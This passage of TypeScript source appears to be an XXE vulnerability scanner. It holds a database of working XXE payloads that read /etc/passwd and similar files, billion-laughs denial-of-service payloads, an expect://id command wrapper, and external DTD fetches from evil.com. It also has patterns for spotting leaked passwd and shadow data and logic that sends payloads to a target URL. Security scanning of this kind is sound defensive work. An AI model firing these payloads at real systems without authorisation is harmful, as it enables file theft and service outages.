    const atomPayloads: { xml: string; contentType: ContentType }[] = [];
    const rssPayloads: { xml: string; contentType: ContentType }[] = [];

    // SOAP envelope with XXE
    soapPayloads.push({
      xml: `<?xml version="1.0"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"
                   SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
  <!DOCTYPE SOAP-ENV:Envelope [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <SOAP-ENV:Body>
    <m:GetStockPrice xmlns:m="http://example.org">
      <Symbol>&xxe;</Symbol>
    </m:GetStockPrice>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>`,
      contentType: ContentType.APPLICATION_SOAP_XML,
    });

    soapPayloads.push({
      xml: `<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope">
  <!DOCTYPE soap:Envelope [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <soap:Header/>
  <soap:Body>
    <getData>&xxe;</getData>
  </soap:Body>
</soap:Envelope>`,
      contentType: ContentType.APPLICATION_SOAP_XML,
    });

    soapPayloads.push({
      xml: `<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <!DOCTYPE soapenv:Envelope [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <soapenv:Header/>
  <soapenv:Body>
    <Request>
      <Data>&xxe;</Data>
    </Request>
  </soapenv:Body>
</soapenv:Envelope>`,
      contentType: ContentType.APPLICATION_SOAP_XML,
    });

    // Atom feed with XXE
    atomPayloads.push({
      xml: `<?xml version="1.0" encoding="utf-8"?>
<feed xmlns="http://www.w3.org/2005/Atom">
  <!DOCTYPE feed [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <title>Example Feed</title>
  <entry>
    <title>&xxe;</title>
  </entry>
</feed>`,
      ContentType: ContentType.APPLICATION_ATOM_XML,
    });

    atomPayloads.push({
      xml: `<?xml version="1.0" encoding="utf-8"?>
<feed xmlns="http://www.w3.org/2005/Atom">
  <!DOCTYPE feed [
    <!ENTITY xxe SYSTEM "file:///etc/hostname">
  ]>
  <id>urn:uuid:test</id>
  <updated>2024-01-01T00:00:00Z</updated>
  <author><name>&xxe;</name></author>
</feed>`,
      contentType: ContentType.APPLICATION_ATOM_XML,
    });

    // RSS feed with XXE
    rssPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0">
  <!DOCTYPE rss [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <channel>
    <title>&xxe;</title>
  </channel>
</rss>`,
      contentType: ContentType.APPLICATION_RSS_XML,
    });

    rssPayloads.push({
      xml: `<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0" xmlns:atom="http://www.w3.org/2005/Atom">
  <!DOCTYPE rss [
    <!ENTITY xxe SYSTEM "file:///etc/hosts">
  ]>
  <channel>
    <item>
      <description>&xxe;</description>
    </item>
  </channel>
</rss>`,
      contentType: ContentType.APPLICATION_RSS_XML,
    });

    this.payloads.set(XXEPayloadType.SOAP_ENVELOPE, soapPayloads);
    this.payloads.set(XXEPayloadType.ATOM_FEED, atomPayloads);
    this.payloads.set(XXEPayloadType.RSS_FEED, rssPayloads);

    // PDF placeholder (would require actual PDF structure)
    this.payloads.set(XXEPayloadType.PDF_UPLOAD, [{
      xml: `%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj

% XXE test - real PDF XXE requires embedded XML stream
`,
      contentType: ContentType.APPLICATION_OCTET_STREAM,
    }]);
  }

  /**
   * DoS detection payloads (with safe limits)
   */
  private initDosPayloads(): void {
    const billionLaughs: { xml: string; contentType: ContentType }[] = [];
    const yamlBomb: { xml: string; contentType: ContentType }[] = [];
    const entityExpansion: { xml: string; contentType: ContentType }[] = [];

    // Billion laughs attack (limited expansion for safe testing)
    billionLaughs.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<lolz>&lol4;</lolz>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Smaller version for quick testing
    billionLaughs.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE bomb [
  <!ENTITY a "AAAAAA">
  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
  <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
]>
<bomb>&c;</bomb>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // YAML bomb variant (XML format)
    yamlBomb.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE yamlbomb [
  <!ENTITY a "AAAAAAAAAAAAAAAAAAAA">
  <!ENTITY b "&a;&a;&a;&a;&a;">
  <!ENTITY c "&b;&b;&b;&b;&b;">
  <!ENTITY d "&c;&c;&c;&c;&c;">
]>
<yamlbomb>&d;</yamlbomb>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Entity expansion loop
    entityExpansion.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe "file:///etc/passwd">
  <!ENTITY xxe1 "&xxe;">
  <!ENTITY xxe2 "&xxe1;">
  <!ENTITY xxe3 "&xxe2;">
  <!ENTITY xxe4 "&xxe3;">
]>
<foo>&xxe4;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Recursive entity
    entityExpansion.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe "AAAAAAA">
  <!ENTITY xxe1 "&xxe;&xxe;&xxe;&xxe;&xxe;">
  <!ENTITY xxe2 "&xxe1;&xxe1;&xxe1;&xxe1;&xxe1;">
]>
<foo>&xxe2;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Quadratic expansion
    entityExpansion.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY a "X">
  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
  <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">
]>
<foo>&c;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.DOS_BILLION_LAUGHS, billionLaughs);
    this.payloads.set(XXEPayloadType.DOS_YAML_BOMB, yamlBomb);
    this.payloads.set(XXEPayloadType.DOS_ENTITY_EXPANSION, entityExpansion);
  }

  /**
   * Error-based XXE detection payloads
   */
  private initErrorBasedPayloads(): void {
    const payloads: { xml: string; contentType: ContentType }[] = [];

    // Trigger error that reveals file contents
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///nonexistent/etc/passwd">
]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/nonexistentfile.xyz">
]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Error via parameter entity
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % error "<!ENTITY &#x25; exfil SYSTEM 'file://nonexistent/%file;'>">
  %error;
  %exfil;
]>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Invalid URI scheme to trigger error
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "gopher://localhost:70/etc/passwd">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Expect:// wrapper (PHP)
    payloads.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.ERROR_BASED, payloads);
  }

  /**
   * Advanced XXE payloads
   */
  private initAdvancedPayloads(): void {
    const externalDtd: { xml: string; contentType: ContentType }[] = [];
    const cdataInjection: { xml: string; contentType: ContentType }[] = [];
    const commentBased: { xml: string; contentType: ContentType }[] = [];
    const processingInstruction: { xml: string; contentType: ContentType }[] = [];

    // External DTD inclusion
    externalDtd.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://evil.com/evil.dtd">
  %dtd;
]>
<foo>&exfil;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    externalDtd.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo SYSTEM "http://evil.com/evil.dtd">
<foo>test</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Local DTD file inclusion
    externalDtd.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo SYSTEM "/usr/share/xml/xhtml/xhtml-lat1.ent">
<foo>&xxe;</foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // CDATA injection
    cdataInjection.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><![CDATA[Start]]>&xxe;<![CDATA[End]]></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Comment-based extraction
    commentBased.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><!-- &xxe; --></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    commentBased.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]>
<foo><!-- Data: &xxe; --></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    // Processing instruction target
    processingInstruction.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo><?pi-target &xxe;?></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    processingInstruction.push({
      xml: `<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<foo><?xml-stylesheet href="&xxe;"?></foo>`,
      contentType: ContentType.APPLICATION_XML,
    });

    this.payloads.set(XXEPayloadType.EXTERNAL_DTD, externalDtd);
    this.payloads.set(XXEPayloadType.CDATA_INJECTION, cdataInjection);
    this.payloads.set(XXEPayloadType.COMMENT_BASED, commentBased);
    this.payloads.set(XXEPayloadType.PROCESSING_INSTRUCTION, processingInstruction);
  }

  /**
   * Get payloads by type
   */
  getByType(type: XXEPayloadType): { xml: string; contentType: ContentType }[] {
    return this.payloads.get(type) || [];
  }

  /**
   * Get all payloads
   */
  getAll(): Map<XXEPayloadType, { xml: string; contentType: ContentType }[]> {
    return this.payloads;
  }

  /**
   * Get total payload count
   */
  getTotalCount(): number {
    let count = 0;
    for (const payloads of this.payloads.values()) {
      count += payloads.length;
    }
    return count;
  }

  /**
   * Get filtered payloads
   */
  getFiltered(
    includeTypes?: XXEPayloadType[],
    excludeTypes?: XXEPayloadType[]
  ): Map<XXEPayloadType, { xml: string; contentType: ContentType }[]> {
    const result = new Map<XXEPayloadType, { xml: string; contentType: ContentType }[]>();

    for (const [type, payloads] of this.payloads) {
      if (excludeTypes && excludeTypes.includes(type)) {
        continue;
      }
      if (!includeTypes || includeTypes.includes(type)) {
        result.set(type, payloads);
      }
    }

    return result;
  }

  /**
   * Update OOB callback URLs in payloads
   */
  updateOobUrls(httpCallback: string, dnsDomain: string): void {
    // This would update blind XXE payloads with actual callback URLs
    // Implementation depends on how payloads are structured
  }
}

// ============================================================================
// Pattern Matching Engine
// ============================================================================

/**
 * Response pattern matching for detecting successful XXE exploitation
 */
class XXEPatternMatcher {
  private unixFilePatterns: Map<string, RegExp[]> = new Map();
  private windowsFilePatterns: Map<string, RegExp[]> = new Map();
  private errorPatterns: RegExp[];

  constructor() {
    this.initializePatterns();
  }

  /**
   * Initialize file content patterns
   */
  private initializePatterns(): void {
    // Unix/Linux file patterns
    this.unixFilePatterns.set('passwd', [
      /root:.*:0:0:/,
      /daemon:.*:1:1:/,
      /bin:(?!.*cache)/,
      /nobody:.*:.*:.*:/,
      /www-data:.*:.*:.*:/,
      /sshd:.*:.*:.*:/,
      /mysql:.*:.*:.*:/,
      /\/bin\/bash/,
      /\/bin\/sh/,
      /\/usr\/sbin\/nologin/,
      /\/bin\/sync/,
      /\/usr\/bin\/python/,
    ]);

    this.unixFilePatterns.set('shadow', [
      /root:\$[0-9a-zA-Z\$\.]{20,}:/,
      /\$1\$[a-zA-Z0-9\/.]{8,}\$/,
      /\$5\$round/,
      /\$6\$round/,
      /\$y\$j9T/,
      /^[^:]+:\$[0-9a-zA-Z\$]/,
    ]);

    this.unixFilePatterns.set('hosts', [
      /127\.0\.0\.1\s+localhost/,
      /::1\s+localhost/,
      /255\.255\.255\.255\b/,
      /broadcasthost/,
    ]);

    this.unixFilePatterns.set('hostname', [
      /^[a-zA-Z0-9][a-zA-Z0-9.-]{0,253}$/,
    ]);

    this.unixFilePatterns.set('resolv.conf', [
      /nameserver\s+\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}/,
      /nameserver\s+[a-zA-Z0-9.-]+/,
      /search\s+.+/,
    ]);

    this.unixFilePatterns.set('issue', [
      /(Ubuntu|Debian|CentOS|Red Hat|Fedora|Arch Linux)/i,
      /Kernel \r?\n/,
    ]);

    // Windows file patterns
    this.windowsFilePatterns.set('win.ini', [
      /\[fonts\]/,
      /\[extensions\]/,
      /\[files\]/,
      /\[mail\]/,
      /\[MCI extensions\]/,
      /for 16-bit app support/i,
    ]);

    this.windowsFilePatterns.set('hosts', [
      /127\.0\.0\.1\s+localhost/i,
      /localhost/i,
    ]);

    this.windowsFilePatterns.set('boot.ini', [
      /\[boot loader\]/i,
      /\[operating systems\]/i,
      /timeout=\d+/i,
      /default=multi/i,
    ]);

    // Error patterns indicating potential vulnerability
    this.errorPatterns = [
      /XML(?: parsing)? error/i,
      /entity.*not found/i,
      /undeclared entity/i,
      /reference to undeclared entity/i,
      /failed to parse/i,
      /syntax error/i,
      /premature end of data/i,
      /invalid byte.*position/i,
      /invalid character/i,
      /encoding error/i,
      /input ended before/i,
      /expected.*found/i,
      /error.*line \d+/i,
      /error.*column \d+/i,
      /could not resolve entity/i,
      /cannot load resource/i,
      /resource.*not found/i,
      /connection refused/i,
      /connection timed out/i,
      /no such file or directory/i,
      /permission denied/i,
      /access is denied/i,
      /system identifier.*required/i,
      /external entity/i,
      /doctype/i,
      /dtd/i,
      /entity.*expansion/i,
      /entity.*limit/i,
      /denied/i,
      /blocked/i,
      /security/i,
      /unsafe/i,
      /xxe/i,
      /xml external/i,
    ];
  }

  /**
   * Check response for file content patterns
   */
  checkForFileContent(responseBody: string, targetFile: string, osType: TargetOS): {
    matched: boolean;
    evidence: string;
    pattern: string;
  } {
    const patterns = osType === TargetOS.WINDOWS ? this.windowsFilePatterns : this.unixFilePatterns;

    for (const [file, regexList] of patterns) {
      if (targetFile.toLowerCase().includes(file.toLowerCase())) {
        for (const regex of regexList) {
          const match = responseBody.match(regex);
          if (match && match[0]) {
            return {
              matched: true,
              evidence: match[0].substring(0, 200),
              pattern: regex.source,
            };
          }
        }
      }
    }

    // Generic check for any known pattern
    for (const [, regexList] of patterns) {
      for (const regex of regexList) {
        const match = responseBody.match(regex);
        if (match && match[0]) {
          return {
            matched: true,
            evidence: match[0].substring(0, 200),
            pattern: regex.source,
          };
        }
      }
    }

    return { matched: false, evidence: '', pattern: '' };
  }

  /**
   * Check for error messages that might indicate XXE processing
   */
  checkForErrors(responseBody: string): { hasError: boolean; errorMessages: string[] } {
    const errors: string[] = [];

    for (const pattern of this.errorPatterns) {
      const match = responseBody.match(pattern);
      if (match && match[0]) {
        errors.push(match[0]);
      }
    }

    return {
      hasError: errors.length > 0,
      errorMessages: errors.slice(0, 10),
    };
  }

  /**
   * Check for DoS indicators (very slow response, memory issues)
   */
  checkForDosIndicators(
    responseTime: number,
    normalResponseTime: number,
    responseSize: number
  ): { likelyDos: boolean; reason: string } {
    // If response took significantly longer than baseline
    if (responseTime > normalResponseTime * 10 && responseTime > 5000) {
      return {
        likelyDos: true,
        reason: `Response time (${responseTime}ms) significantly exceeds baseline (${normalResponseTime}ms)`,
      };
    }

    // If response size indicates massive expansion
    if (responseSize > 10000000) { // 10MB+
      return {
        likelyDos: true,
        reason: `Response size (${responseSize} bytes) suggests entity expansion DoS`,
      };
    }

    return { likelyDos: false, reason: '' };
  }

  /**
   * Calculate confidence score
   */
  calculateConfidence(
    statusCode: number,
    responseBody: string,
    fileContentMatch: { matched: boolean },
    errorCheck: { hasError: boolean },
    responseTime: number,
    baselineTime: number
  ): number {
    let confidence = 0;

    // Status code analysis
    if (statusCode === 200) {
      confidence += 0.25;
    } else if (statusCode === 400 || statusCode === 500) {
      confidence += 0.15; // Errors might indicate XML processing occurred
    } else if (statusCode === 403 || statusCode === 404) {
      confidence += 0.1;
    }

    // File content match is strongest indicator
    if (fileContentMatch.matched) {
      confidence += 0.45;
    }

    // Error messages can indicate XXE processing
    if (errorCheck.hasError) {
      // Count relevant errors
      const relevantErrors = errorCheck.errorMessages.filter(e =>
        /entity|xml|dtd|parse|external/i.test(e)
      );
      confidence += Math.min(0.25, relevantErrors.length * 0.05);
    }

    // Time-based analysis
    const timeRatio = responseTime / Math.max(baselineTime, 1);
    if (timeRatio > 3 && timeRatio < 20) {
      confidence += 0.1; // Some delay but not DoS-level
    }

    return Math.min(1.0, confidence);
  }
}

// ============================================================================
// HTTP Client
// ============================================================================

/**
 * Custom HTTP client for making requests
 */
class XXEHttpClient {
  private defaultHeaders: Record<string, string> = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Accept': '*/*',
    'Accept-Language': 'en-US,en;q=0.5',
    'Connection': 'keep-alive',
  };

  private timeout: number;
  private maxResponseSize: number;

  constructor(timeout: number = 15000, maxResponseSize: number = 10485760) {
    this.timeout = timeout;
    this.maxResponseSize = maxResponseSize;
  }

  /**
   * Make an HTTP request with XML body
   */
  async sendXml(
    url: string,
    xmlData: string,
    contentType: ContentType,
    method: string = 'POST',
    extraHeaders?: Record<string, string>
  ): Promise<{ status: number; headers: Headers; body: string; time: number }> {
    const startTime = Date.now();

    try {
      const headers = {
        ...this.defaultHeaders,
        'Content-Type': contentType,
        ...extraHeaders,
      };

      const options: RequestInit = {
        method,
        headers,
        body: xmlData,
        redirect: 'follow',
        signal: AbortSignal.timeout(this.timeout),
      };

      const response = await fetch(url, options);

      let responseBody = '';
      try {
        const buffer = await response.arrayBuffer();
        responseBody = new TextDecoder().decode(buffer).substring(0, this.maxResponseSize);
      } catch {
        responseBody = '[Unable to read response body]';
      }

      const endTime = Date.now();

      return {
        status: response.status,
        headers: response.headers,
        body: responseBody,
        time: endTime - startTime,
      };
    } catch (error) {
      const endTime = Date.now();

      if (error instanceof Error) {
        if (error.name === 'AbortError') {
          throw new Error(`Request timed out after ${this.timeout}ms`);
        }
        throw error;
      }

      throw new Error(`Unknown error: ${error}`);
    }
  }
}

// ============================================================================
// Main Scanner Class
// ============================================================================

/**
 * XML External Entity (XXE) Vulnerability Scanner
 */
export class XXEScanner {
  private payloadDatabase: XXEPayloadDatabase;
  private patternMatcher: XXEPatternMatcher;
  private httpClient: XXEHttpClient;
  private config: Required<XXEScannerConfig>;

  constructor(config: XXEScannerConfig) {
    this.payloadDatabase = new XXEPayloadDatabase();
    this.patternMatcher = new XXEPatternMatcher();
    this.httpClient = new XXEHttpClient(config.timeout || 15000);

    this.config = {
      targetUrl: config.targetUrl,
      method: config.method || 'POST',
      headers: config.headers || {},
      timeout: config.timeout || 15000,
      concurrency: config.concurrency || 5,
      targetOS: config.targetOS || TargetOS.BOTH,
      includePayloadTypes: config.includePayloadTypes || [],
      excludePayloadTypes: config.excludePayloadTypes || [],
      oobCallbackUrl: config.oobCallbackUrl || '',
      oobCallbackDomain: config.oobCallbackDomain || '',
      enableDosTesting: config.enableDosTesting ?? false,
      maxEntityExpansion: config.maxEntityExpansion || 100000,
      followRedirects: config.followRedirects !== undefined ? config.followRedirects : true,
      customTargetFiles: config.customTargetFiles || [],
    };
  }

  /**
   * Run a full XXE scan against the target
   */
  async scan(): Promise<XXEScanResult> {
    const startTime = Date.now();

    // Get filtered payloads
    const payloads = this.payloadDatabase.getFiltered(
      this.config.includePayloadTypes.length > 0 ? this.config.includePayloadTypes : undefined,
      this.config.excludePayloadTypes.length > 0 ? this.config.excludePayloadTypes : undefined
    );

    // Skip DoS payloads unless explicitly enabled
    if (!this.config.enableDosTesting) {
      payloads.delete(XXEPayloadType.DOS_BILLION_LAUGHS);
      payloads.delete(XXEPayloadType.DOS_YAML_BOMB);
      payloads.delete(XXEPayloadType.DOS_ENTITY_EXPANSION);
    }

    // Get baseline response
    const baseline = await this.getBaselineResponse();

    const results: XXEPayloadResult[] = [];
    let vulnerabilitiesFound = 0;
    const totalPayloadsTested = this.countTotalPayloads(payloads);

    // Test each payload type
    for (const [type, typePayloads] of payloads) {
      const typeResults = await this.testPayloads(
        type,
        typePayloads,
        baseline
      );
      
      results.push(...typeResults);
      vulnerabilitiesFound += typeResults.filter(r => r.vulnerable).length;
    }

    const scanDuration = Date.now() - startTime;

    return {
      target: this.config.targetUrl,
      timestamp: new Date().toISOString(),
      totalPayloadsTested,
      vulnerabilitiesFound,
      results,
      summary: this.generateSummary(results, scanDuration),
      detectedOS: this.config.targetOS,
    };
  }

  /**
   * Quick scan with essential payloads only
   */
  async quickScan(): Promise<XXEScanResult> {
    const quickConfig = {
      ...this.config,
      includePayloadTypes: [
        XXEPayloadType.BASIC_FILE_READ,
        XXEPayloadType.PARAMETER_ENTITY,
        XXEPayloadType.ERROR_BASED,
      ],
    };

    const quickScanner = new XXEScanner(quickConfig);
    return quickScanner.scan();
  }

  /**
   * Comprehensive scan including all payload types
   */
  async comprehensiveScan(): Promise<XXEScanResult> {
    return this.scan();
  }

  /**
   * Blind XXE focused scan
   */
  async blindXXEScan(oobCallbackUrl?: string): Promise<XXEScanResult> {
    const blindConfig = {
      ...this.config,
      includePayloadTypes: [
        XXEPayloadType.BLIND_OOB_HTTP,
        XXEPayloadType.BLIND_OOB_DNS,
        XXEPayloadType.BLIND_OOB_FTP,
        XXEPayloadType.PARAMETER_ENTITY,
        XXEPayloadType.EXTERNAL_DTD,
      ],
      oobCallbackUrl: oobCallbackUrl || this.config.oobCallbackUrl,
    };

    const blindScanner = new XXEScanner(blindConfig);
    return blindScanner.scan();
  }

  /**
   * Encoding-focused scan
   */
  async encodingScan(): Promise<XXEScanResult> {
    const encConfig = {
      ...this.config,
      includePayloadTypes: [
        XXEPayloadType.UTF7_ENCODED,
        XXEPayloadType.UTF16_ENCODED,
        XXEPayloadType.ISO2022JP_ENCODED,
        XXEPayloadType.EBCDIC_ENCODED,
        XXEPayloadType.CONTENT_TYPE_MODIFIED,
      ],
    };

    const encScanner = new XXEScanner(encConfig);
    return encScanner.scan();
  }

  /**
   * Get baseline response for comparison
   */
  private async getBaselineResponse(): Promise<{ status: number; body: string; size: number; time: number }> {
    try {
      const response = await this.httpClient.sendXml(
        this.config.targetUrl,
        '<test>baseline</test>',
        ContentType.APPLICATION_XML,
        this.config.method,
        this.config.headers
      );

      return {
        status: response.status,
        body: response.body,
        size: response.body.length,
        time: response.time,
      };
    } catch (error) {
      return {
        status: 0,
        body: '',
        size: 0,
        time: 0,
      };
    }
  }

  /**
   * Test a batch of payloads
   */
  private async testPayloads(
    type: XXEPayloadType,
    payloads: { xml: string; contentType: ContentType }[],
    baseline: { status: number; body: string; size: number; time: number }
  ): Promise<XXEPayloadResult[]> {
    const results: XXEPayloadResult[] = [];
    const batchSize = this.config.concurrency;

    for (let i = 0; i < payloads.length; i += batchSize) {
      const batch = payloads.slice(i, i + batchSize);
      const batchResults = await Promise.allSettled(
        batch.map(payload => this.testSinglePayload(type, payload, baseline))
      );

      for (const result of batchResults) {
        if (result.status === 'fulfilled') {
          results.push(result.value);
        }
      }
    }

    return results;
  }

  /**
   * Test a single XXE payload
   */
  private async testSinglePayload(
    type: XXEPayloadType,
    payload: { xml: string; contentType: ContentType },
    baseline: { status: number; body: string; size: number; time: number }
  ): Promise<XXEPayloadResult> {
    try {
      const response = await this.httpClient.sendXml(
        this.config.targetUrl,
        payload.xml,
        payload.contentType,
        this.config.method,
        this.config.headers
      );

      // Determine target OS from payload content
      const targetOS = this.detectOSTFromPayload(payload.xml);

      // Analyze response
      const fileContentMatch = this.patternMatcher.checkForFileContent(
        response.body,
        payload.xml,
        targetOS
      );

      const errorCheck = this.patternMatcher.checkForErrors(response.body);

      const dosCheck = this.patternMatcher.checkForDosIndicators(
        response.time,
        baseline.time,
        response.body.length
      );

      const confidence = this.patternMatcher.calculateConfidence(
        response.status,
        response.body,
        fileContentMatch,
        errorCheck,
        response.time,
        baseline.time
      );

      // Determine if vulnerable
      const isVulnerable = this.determineVulnerability(
        response,
        fileContentMatch,
        errorCheck,
        dosCheck,
        confidence,
        type
      );

      // Check for OOB triggering
      const oobInfo = this.checkOOBTriggering(type, payload.xml);

      return {
        payloadType: type,
        payload: payload.xml.substring(0, 500) + (payload.xml.length > 500 ? '...' : ''),
        contentType: payload.contentType,
        vulnerable: isVulnerable,
        confidence,
        evidence: fileContentMatch.evidence || errorCheck.errorMessages.join('; ') || undefined,
        responseCode: response.status,
        responseSize: response.body.length,
        responseTime: response.time,
        matchedPattern: fileContentMatch.pattern || undefined,
        oobTriggered: oobInfo.triggered,
        oobUrl: oobInfo.url,
      };
    } catch (error) {
      return {
        payloadType: type,
        payload: payload.xml.substring(0, 500),
        contentType: payload.contentType,
        vulnerable: false,
        confidence: 0,
        evidence: error instanceof Error ? error.message : 'Unknown error',
      };
    }
  }

  /**
   * Detect target OS from payload content
   */
  private detectOSTFromPayload(payload: string): TargetOS {
    if (/\/etc\//.test(payload)) return TargetOS.UNIX;
    if (payload.includes('C:\\') || /windows/i.test(payload)) return TargetOS.WINDOWS;
    return TargetOS.BOTH;
  }

  /**
   * Determine if the response indicates an XXE vulnerability
   */
  private determineVulnerability(
    response: { status: number; body: string; time: number },
    fileContentMatch: { matched: boolean },
    errorCheck: { hasError: boolean },
    dosCheck: { likelyDos: boolean },
    confidence: number,
    type: XXEPayloadType
  ): boolean {
    // High confidence direct file content match
    if (fileContentMatch.matched && confidence >= 0.5) {
      return true;
    }

    // DoS vulnerability detection
    if (dosCheck.likelyDos && this.isDoSPayloadType(type)) {
      return true;
    }

    // Error-based detection with moderate confidence
    if (errorCheck.hasError && confidence >= 0.4) {
      // Check if errors are specifically related to XML/entity processing
      const xmlErrors = errorCheck.errorMessages.filter(e =>
        /entity|xml|dtd|parse|external|doctype/i.test(e)
      );
      if (xmlErrors.length >= 1) {
        return true;
      }
    }

    // High overall confidence
    if (confidence >= 0.65) {
      return true;
    }

    return false;
  }

  /**
   * Check if payload type is a DoS payload
   */
  private isDoSPayloadType(type: XXEPayloadType): boolean {
    return [
      XXEPayloadType.DOS_BILLION_LAUGHS,
      XXEPayloadType.DOS_YAML_BOMB,
      XXEPayloadType.DOS_ENTITY_EXPANSION,
    ].includes(type);
  }

  /**
   * Check for OOB triggering information
   */
  private checkOOBTriggering(type: XXEPayloadType, payload: string): { triggered: boolean; url?: string } {
    const oobTypes = [
      XXEPayloadType.BLIND_OOB_HTTP,
      XXEPayloadType.BLIND_OOB_DNS,
      XXEPayloadType.BLIND_OOB_FTP,
    ];

    if (!oobTypes.includes(type)) {
      return { triggered: false };
    }

    // Extract URL from payload
    const urlMatch = payload.match(/(?:SYSTEM|system)\s+"([^"]+)"/);
    if (urlMatch && urlMatch[1]) {
      return { triggered: true, url: urlMatch[1] };
    }

    return { triggered: false };
  }

  /**
   * Count total payloads
   */
  private countTotalPayloads(payloads: Map<XXEPayloadType, { xml: string; contentType: ContentType }[]>): number {
    let total = 0;
    for (const [, typePayloads] of payloads) {
      total += typePayloads.length;
    }
    return total;
  }

  /**
   * Generate scan summary
   */
  private generateSummary(results: XXEPayloadResult[], duration: number): XXEScanSummary {
    const byPayloadType: Record<string, { tested: number; found: number }> = {};
    const bySeverity: Record<string, number> = {
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      info: 0,
    };

    const dosVulnerabilities: XXEPayloadResult[] = [];

    for (const result of results) {
      // Type stats
      if (!byPayloadType[result.payloadType]) {
        byPayloadType[result.payloadType] = { tested: 0, found: 0 };
      }
      byPayloadType[result.payloadType].tested++;
      if (result.vulnerable) {
        byPayloadType[result.payloadType].found++;

        // Severity based on confidence
        if (result.confidence >= 0.85) {
          bySeverity.critical++;
        } else if (result.confidence >= 0.7) {
          bySeverity.high++;
        } else if (result.confidence >= 0.5) {
          bySeverity.medium++;
        } else if (result.confidence >= 0.3) {
          bySeverity.low++;
        } else {
          bySeverity.info++;
        }

        // Track DoS vulnerabilities separately
        if (this.isDoSPayloadType(result.payloadType)) {
          dosVulnerabilities.push(result);
        }
      }
    }

    // Top vulnerabilities by confidence
    const topVulnerabilities = results
      .filter(r => r.vulnerable)
      .sort((a, b) => b.confidence - a.confidence)
      .slice(0, 10);

    return {
